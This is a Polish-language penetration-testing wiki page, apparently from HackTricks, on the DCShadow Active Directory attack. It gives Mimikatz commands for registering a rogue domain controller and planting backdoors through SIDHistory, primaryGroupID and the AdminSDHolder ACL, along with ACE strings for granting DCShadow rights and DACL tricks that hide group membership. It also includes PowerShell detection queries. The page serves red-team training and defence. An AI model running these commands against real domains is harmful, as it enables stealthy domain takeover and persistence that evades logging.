# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

Rejestruje **nowy kontroler domeny** w AD i używa go do **wysyłania atrybutów** (SIDHistory, SPN-y...) określonych obiektów, **nie** pozostawiając żadnych **dzienników** dotyczących **modyfikacji**. Potrzebujesz uprawnień **DA** i musisz znajdować się w **domenie głównej**.\
Pamiętaj, że użycie nieprawidłowych danych spowoduje pojawienie się dość nieestetycznych logów.<sup>[[2]](#references)</sup>

Do przeprowadzenia ataku potrzebujesz 2 instancji Mimikatz. Jedna z nich uruchomi serwery RPC z uprawnieniami SYSTEM (musisz wskazać tutaj zmiany, które chcesz wprowadzić), a druga instancja posłuży do przesłania wartości:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Zwróć uwagę, że **`elevate::token`** nie zadziała w sesji `mimikatz1`, ponieważ podnosi uprawnienia wątku, a my musimy podnieść **uprawnienia procesu**.\
Możesz też wybrać obiekt „LDAP”: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Możesz wprowadzić zmiany jako DA lub użytkownik z minimalnymi uprawnieniami:

- W obiekcie **domeny**:
  - _DS-Install-Replica_ (dodawanie/usuwanie repliki w domenie)
  - _DS-Replication-Manage-Topology_ (zarządzanie topologią replikacji)
  - _DS-Replication-Synchronize_ (synchronizacja replikacji)
- Obiekt **Sites** (i jego obiekty podrzędne) w **kontenerze Configuration**:
  - _Tworzenie elementu podrzędnego i usuwanie elementu podrzędnego_
- Obiekt **komputera zarejestrowanego jako kontroler domeny (DC)**:
  - _WriteProperty_ (nie Write)
- **Obiekt docelowy**:
  - _WriteProperty_ (nie Write)

Możesz użyć polecenia [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1), aby nadać te uprawnienia użytkownikowi bez uprawnień (pamiętaj, że pozostawi to pewne ślady w logach). Jest to znacznie bardziej restrykcyjne niż posiadanie uprawnień DA.\
Na przykład: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Oznacza to, że nazwa użytkownika _**student1**_ , gdy jest zalogowany na komputerze _**mcorp-student1**_ , ma uprawnienia DCShadow do obiektu _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Używanie DCShadow do tworzenia tylnych furtek

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Nadużywanie grupy podstawowej, luki w enumeracji i wykrywanie

- `primaryGroupID` jest oddzielnym atrybutem od listy grup `member`. DCShadow/DSInternals może zapisać go bezpośrednio (np. ustawić `primaryGroupID=512` dla grupy **Administratorzy domeny**) bez egzekwowania tego przez LSASS na komputerze, ale AD nadal **przenosi** użytkownika: zmiana PGID zawsze usuwa członkostwo w poprzedniej grupie podstawowej (tak samo dzieje się w przypadku dowolnej grupy docelowej), więc nie można zachować członkostwa w poprzedniej grupie podstawowej.<sup>[[1]](#references)</sup>
- Domyślne narzędzia nie pozwalają usunąć użytkownika z jego bieżącej grupy podstawowej (`ADUC`, `Remove-ADGroupMember`), więc zmiana PGID zazwyczaj wymaga bezpośredniego zapisu w katalogu (DCShadow/`Set-ADDBPrimaryGroup`).
- Raportowanie członkostwa jest niespójne:
  - **Uwzględnia** członków wynikających z grupy podstawowej: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Centrum administracyjne.
  - **Pomija** członków wynikających z grupy podstawowej: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit podczas sprawdzania atrybutu `member`, `Get-ADUser <user> -Properties memberOf`.
- Kontrole rekurencyjne mogą pomijać członków grupy podstawowej, jeśli **sama grupa podstawowa jest zagnieżdżona** (np. PGID użytkownika wskazuje zagnieżdżoną grupę należącą do Administratorów domeny); `Get-ADGroupMember -Recursive` ani rekurencyjne filtry LDAP nie zwrócą tego użytkownika, chyba że rekurencja jawnie uwzględnia grupy podstawowe.
- Sztuczki z DACL: atakujący mogą **odmówić prawa ReadProperty** do atrybutu `primaryGroupID` użytkownika (lub do atrybutu grupy `member` w przypadku grup niechronionych przez AdminSDHolder), ukrywając efektywne członkostwo przed większością zapytań PowerShell; `net group` nadal rozpozna członkostwo. W przypadku grup chronionych przez AdminSDHolder takie odmowy zostaną zresetowane.

Przykłady wykrywania/monitorowania:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Porównaj członków grup uprzywilejowanych, zestawiając wyniki `Get-ADGroupMember` z wynikami `Get-ADGroup -Properties member` lub z widokiem w ADSI Edit, aby wykryć rozbieżności spowodowane przez `primaryGroupID` lub ukryte atrybuty.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception — nadawanie uprawnień DCShadow za pomocą DCShadow (bez logów zmodyfikowanych uprawnień)

Na końcu musimy dodać następujące ACE z identyfikatorem SID naszego użytkownika:<sup>[[2]](#references)</sup>

- Do obiektu domeny:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Do obiektu komputera atakującego: `(A;;WP;;;UserSID)`
- Do obiektu użytkownika docelowego: `(A;;WP;;;UserSID)`
- Do obiektu Sites w kontenerze Configuration: `(A;CI;CCDC;;;UserSID)`

Aby pobrać bieżący ACE obiektu: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

W tym przypadku trzeba wprowadzić **kilka zmian**, a nie tylko jedną. W **sesji mimikatz1** (serwerze RPC) użyj parametru **`/stack` przy każdej zmianie**. Następnie wystarczy raz użyć **`/push`** , aby zastosować wszystkie zmiany zebrane na nieautoryzowanym serwerze.

[**Więcej informacji o DCShadow na ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [TrustedSec — przygody z zachowaniem, raportowaniem i wykorzystaniem grup podstawowych](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Opis DCShadow na ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
